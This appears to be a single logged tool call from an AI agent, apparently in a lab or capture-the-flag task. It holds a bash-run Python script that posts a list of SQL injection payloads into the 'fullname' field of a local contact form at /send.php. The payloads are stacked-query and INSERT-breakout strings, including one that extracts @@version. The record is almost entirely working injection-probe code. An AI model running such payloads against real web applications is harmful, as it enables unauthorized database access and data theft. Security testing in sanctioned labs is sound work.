# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse\n\ndef post(fields):\n    body=urllib.parse.urlencode(fields)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=15)\n    c.request('POST','/send.php',body,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); b=r.read().decode(errors='replace'); c.close()\n    return ('Contact sent successfully' in b)\n\nbase={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}\n# INSERT 场景堆叠注入常用 ' ; 前缀\nstacked=[\n \"test'; SELECT 1-- \",\n \"test';SELECT 1-- \",\n \"test',1,2)-- \",\n \"test'),1-- \",\n \"test',@@version)-- \",\n \"test',1)-- \",\n \"test' AND 1=(SELECT 1)-- \",\n]\nfor p in stacked:\n    print(repr(p), post({**base,'fullname':p}))\nPY"},"identifier":"stacked_insert_probe"}
```

